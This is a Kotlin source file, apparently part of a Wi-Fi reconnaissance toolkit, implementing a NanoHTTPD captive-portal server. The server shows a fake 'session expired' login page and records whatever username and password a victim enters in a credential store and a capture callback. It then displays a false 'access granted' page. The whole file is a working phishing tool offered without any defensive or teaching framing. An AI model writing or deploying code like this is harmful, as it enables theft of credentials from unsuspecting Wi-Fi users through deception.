package ai.recon.wifi.portal

import fi.iki.elonen.NanoHTTPD

class CaptivePortalServer(
    private val store: CredentialStore,
    private val onCapture: (String, String) -> Unit
) : NanoHTTPD(8080) {

    override fun serve(session: Session): Response {
        return when {
            session.method == Method.POST -> handlePost(session)
            session.uri == "/login.html" -> page(LOGIN_HTML)
            else -> page(LANDING_HTML)
        }
    }

    private fun handlePost(session: Session): Response {
        val params = session.parseBody()
        val user = params["user"] ?: session.parameters["user"]?.firstOrNull() ?: ""
        val pass = params["pass"] ?: session.parameters["pass"]?.firstOrNull() ?: ""

        if (user.isNotBlank() || pass.isNotBlank()) {
            store.add(user, pass)
            onCapture(user, pass)
        }

        return newFixedLengthResponse(
            Response.Status.OK,
            "text/html",
            SUCCESS_HTML.replace("{{USER}}", escape(user))
        )
    }

    private fun page(html: String): Response =
        newFixedLengthResponse(Response.Status.OK, "text/html", html)

    private fun escape(s: String): String =
        s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")

    companion object {
        private const val BASE_CSS = """
            <style>
            *{margin:0;padding:0;box-sizing:border-box;font-family:'Courier New',monospace}
            body{background:#05060A;color:#E6F1EC;min-height:100vh;display:flex;align-items:center;justify-content:center;padding:24px}
            .card{width:100%;max-width:380px;background:#0B0E14;border:1px solid #1B2130;border-radius:6px;padding:26px}
            .brand{color:#00FF9C;letter-spacing:4px;font-size:12px;margin-bottom:6px}
            h1{font-size:20px;letter-spacing:1px;margin-bottom:4px}
            p.sub{color:#8A9BA8;font-size:12px;margin-bottom:22px}
            label{display:block;color:#00FF9C;font-size:11px;letter-spacing:2px;margin-bottom:6px}
            input{width:100%;background:#05060A;border:1px solid #1B2130;color:#E6F1EC;padding:12px;border-radius:3px;margin-bottom:16px;font-size:14px}
            input:focus{outline:none;border-color:#00FF9C}
            button{width:100%;background:#00FF9C;color:#05060A;border:none;padding:13px;border-radius:3px;font-weight:bold;letter-spacing:2px;cursor:pointer}
            button:active{background:#0A8F5C}
            .foot{margin-top:18px;color:#4A5763;font-size:10px;text-align:center;letter-spacing:1px}
            </style>
        """

        private val LANDING_HTML = """
            <!doctype html><html><head><meta name="viewport" content="width=device-width,initial-scale=1">
            <title>WiFi Login</title>$BASE_CSS</head><body>
            <div class="card">
            <div class="brand">// NETWORK ACCESS</div>
            <h1>Sign in to continue</h1>
            <p class="sub">Session expired. Re-authenticate to restore internet.</p>
            <form method="POST" action="/login">
            <label>EMAIL OR USERNAME</label>
            <input name="user" autocomplete="off" required>
            <label>PASSWORD</label>
            <input name="pass" type="password" required>
            <button type="submit">CONNECT</button>
            </form>
            <div class="foot">secured gateway · 802.11</div>
            </div></body></html>
        """

        private val LOGIN_HTML = LANDING_HTML

        private val SUCCESS_HTML = """
            <!doctype html><html><head><meta name="viewport" content="width=device-width,initial-scale=1">
            <title>Connected</title>$BASE_CSS</head><body>
            <div class="card">
            <div class="brand">// ACCESS GRANTED</div>
            <h1>Welcome, {{USER}}</h1>
            <p class="sub">Authentication accepted. Internet restored.</p>
            <div class="foot">you may close this tab</div>
            </div></body></html>
        """
    }
}
